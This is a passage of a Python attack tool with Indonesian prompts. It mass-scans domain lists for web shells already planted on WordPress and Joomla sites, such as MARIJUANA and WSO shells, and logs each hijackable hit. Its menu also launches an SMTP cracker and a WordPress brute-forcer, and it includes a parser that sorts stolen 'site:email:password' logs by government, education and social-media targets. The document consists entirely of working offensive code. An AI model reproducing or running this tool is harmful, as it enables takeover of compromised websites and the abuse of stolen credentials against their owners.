                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/colors/maro.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/css/colors/maro.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/colors/maro.php\n')
            else:
                pass
        site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/css/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/css/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/mari.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/plugins/owfsmac/mar.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/owfsmac/mar.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/plugins/owfsmac/mar.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/owfsmac/mar.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/css/maro.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/maro.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/css/maro.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/css/maro.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/includes/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/includes/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/includes/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/includes/mari.php\n')
            else:
                pass  
        site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/maint/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/maint/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/maint/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/maint/mari.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-admin/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-admin/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-admin/mari.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/mari.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/plugins/aryabot/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/aryabot/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/plugins/aryabot/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/aryabot/mari.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/plugins/aryabot/mar.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/aryabot/mar.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/plugins/aryabot/mar.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/aryabot/mar.php\n')
            else:
                
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-content/plugins/owfsmac/maro.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/owfsmac/maro.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-content/plugins/owfsmac/maro.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-content/plugins/owfsmac/maro.php\n')
            else:
                pass
                site = 'http://' + code_shell.url_domain(url)
        check = requests.get(site+'/wp-includes/mari.php',headers=code_shell.headers, allow_redirects=True,timeout=15)
        if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                succesmar(site)
                open('results/MARIJUANA.txt', 'a').write(site + '/wp-includes/mari.php\n')
        else:
            site = 'https://' + code_shell.url_domain(url)
            check = requests.get(site+'/wp-includes/mari.php',headers=code_shell.headers, allow_redirects=True,verify=False ,timeout=15)
            if ('//0x5a455553.github.io/MARIJUANA/icon.png' in check.content.decode("utf-8")):
                    succesmar(site)
                    open('results/MARIJUANA.txt', 'a').write(site + '/wp-includes/mari.php\n')
            else:
                pass
    except:
        pass

def checkWso(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)

        check = requests.get(url_http + '/weso.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/weso.php\n')
        else:
            failed(url_http)

        check = requests.get(url_http + '/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/updates.php\n')

        check = requests.get(url_http + '/libraries/legacy/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/legacy/updates.php\n')

        check = requests.get(url_http + '/web/libraries/legacy/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/web/libraries/legacy/updates.php\n')

        check = requests.get(url_http + '/plugins/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/plugins/updates.php\n')

        check = requests.get(url_http + '/includes/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/includes/updates.php\n')

        check = requests.get(url_http + '/logs/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/logs/updates.php\n')

        check = requests.get(url_http + '/templates/protostar/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/templates/protostar/updates.php\n')

        check = requests.get(url_http + '/libraries/phpmailer/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/phpmailer/updates.php\n')

        check = requests.get(url_http + '/libraries/vendor/updates.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/vendor/updates.php\n')

        check = requests.get(url_http + '/wp.-.admin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp.-.admin.php\n')

        check = requests.get(url_http + '/.well-known/pki-validation/wp.-.admin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/pki-validation/wp.-.admin.php\n')

        check = requests.get(url_http + '/templates/beez3/wp.-.admin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/templates/beez3/wp.-.admin.php\n')

        check = requests.get(url_http + '/libraries/wp.-.admin.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/libraries/wp.-.admin.php\n')

        check = requests.get(url_http + '/.well-known/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<b>Yanz Webshell!</b>' in check.text or "Upload file: </span>" in check.text or "Uname:" in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/wso112233.php\n')

        check = requests.get(url_http + '/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wso112233.php\n')

        check = requests.get(url_http + '/.well-knownold/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-knownold/wso112233.php\n')

        check = requests.get(url_http + '/.well-known/acme-challenge/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/acme-challenge/wso112233.php\n')

        check = requests.get(url_http + '/.well-known/pkivalidation/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/pkivalidation/wso112233.php\n')

        check = requests.get(url_http + '/wp-content/plugins/wso112233.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-content/plugins/wso112233.php\n')
           
    except Exception as e:
        failed(url_http)

def lazy_load_log_file(file_name):
    with open(file_name, 'r') as file:
        for line in file:
            yield line
         
def logs_extractor(log_file):
    highsite_pattern = re.compile(r'.*(\.ac|\.gov|\.edu|\.go|\.gob).*')
    with open("results_logs/highdomains_logs.txt", 'w') as randomsite, \
         open("results_logs/id_logs.txt", 'w') as idlogs, \
         open("results_logs/facebook_logs.txt", 'w') as facebook, \
         open("results_logs/instagram_logs.txt", 'w') as instagram, \
         open("results_logs/spotify_logs.txt", 'w') as spotify, \
         open("results_logs/github_logs.txt", 'w') as github:
        
        for line in lazy_load_log_file(log_file):
            parts = line.strip().split(":", 2)
            if len(parts) < 3:
                print(f"Format tidak sesuai: {line.strip()}")
                continue

            site, email, password = parts

            if highsite_pattern.match(line):
                randomsite.write(f"{site}:{email}:{password}\n")
                print("[HIGHSITE] " + line.strip())
                
            if "sch.id" in line or "go.id" in line or "ac.id" in line or "co.id" in line:
                idlogs.write(f"{site}:{email}:{password}\n")
                print("[ID LOGS] " + line.strip())
                
            if "facebook.com" in line:
                facebook.write(f"{site}:{email}:{password}\n")
                print("[FB] " + line.strip())
                
            if "instagram.com" in line:
                instagram.write(f"{site}:{email}:{password}\n")
                print("[IG] " + line.strip())
                
            if "accounts.spotify.com" in line:
                spotify.write(f"{site}:{email}:{password}\n")
                print("[SPOTIFY] " + line.strip())


if __name__ == "__main__":
    createDirectory()
    createDirectorys()
    createDirectoryd()
    data = "good"
    try:
        if 'good' in data:
            targets = []
            os.system('cls' if os.name == 'nt' else 'clear')
            print(Colorate.Vertical(Colors.DynamicMIX((Col.red, Col.black)), Center.XCenter(banner)))
            pilihan = input(f"\n\n>>( Enter Your Choice: {yellow}")
            if "1" in pilihan or "Shell" in pilihan:
                filedomain = input(f"{reset}>> Enter list domain (example: list.txt): {fg}")
                with open(filedomain, mode='r') as file:
                    for line in file:
                        targets.append(line.strip())
                result = clear(targets)
                try:
                    with open(filedomain, "w") as output_file:
                        for domain in result:
                            output_file.write(domain + "\n")
                    print(dapatinfofile(filedomain))
                    print("[!] Note!\nwaktu di ambil dari Indonesia bagian barat\n")
                    enter = input("Run Script (Y/N): ")
                    if "y" in enter or "Y" in enter or "yes" in enter:
                        raw = []
                        with open(filedomain, mode='r') as file:
                            for line in file:
                                raw.append(line.strip())
                        threads = input("Threads(50-90): ")
                        if threads.isdigit():
                            mp = Pool(int(threads))
                            mp.map(shellscanner, raw)
                            mp.close()
                            mp.join()
                        else:
                            print(f' -| Error: {fr}only number')
                    else:
                        print(f' -| Error: {fr}canceled')
                except Exception as e:
                    print(f' -| Error: {fr}{e}')
                                            
            if "2" in pilihan:
                filedomain = input(f"{reset}>> Enter list domain (example: list.txt): {fg}")
                with open(filedomain, mode='r') as file:
                    for line in file:
                        targets.append(line.strip())
                result = clear(targets)
                try:
                    with open(filedomain, "w") as output_file:
                        for domain in result:
                            output_file.write(domain + "\n")
                    print(dapatinfofile(filedomain))
                    print("[!] Note!\nwaktu di ambil dari Indonesia bagian barat\n")
                    enter = input("Run Script (Y/N): ")
                    if "y" in enter or "Y" in enter or "yes" in enter:
                        raw = []
                        with open(filedomain, mode='r') as file:
                            for line in file:
                                raw.append(line.strip())
                        threads = input("Threads(50-100): ")
                        if threads.isdigit():
                            mp = Pool(int(threads))
                            mp.map(scan_website, raw)
                            mp.close()
                            mp.join()
                        else:
                            print(f' -| Error: {fr}only number')
                    else:
                        print(f' -| Error: {fr}canceled')
                except Exception as e:
                    print(f' -| Error: {fr}{e}')
            if "3" in pilihan:
                os.system("python2 Exploits/CrackSMTPs.py")
                sys.exit(1)
            if "4" in pilihan:
                print(bannerbf)
                listnya = input("- List : ")
                if not listnya.strip():
                    listnya = "cms/wordpress.txt"
                    print('List Default Set "cms/wordpress.txt"')
                l = list(dict.fromkeys(open(listnya).read().splitlines()))
                thread = int(input("- Thread : "))
                if not listnya.strip():
                    thread = 50
                    print('Thread Default Set "50"')
                pool = Pool(thread)
                pool.map(Wordpress.startBrute, l)
                pool.close()
                pool.join()                
            if "5" in pilihan:
                print(Colorate.Vertical(Colors.DynamicMIX((Col.light_blue, Col.cyan)), Center.XCenter(bannerlogs + "\n\n")))
                filelogs = input(">> Logs File: ")
                logs_extractor(filelogs)
            else:
                print(f"{fr}Please Enter Right Choice!")
        else:         
            print(Colorate.Vertical(Colors.DynamicMIX((Col.light_blue, Col.cyan)), Center.XCenter("\n\n\n\n\n\n\n\n\n\n\n\n\n\nstatus: " + data + "\n\n\n\n\n\n\n\n\n\n\n\n\n\n")))
                
    except Exception as e:
        print(f' -| Error: {fr}{e}')

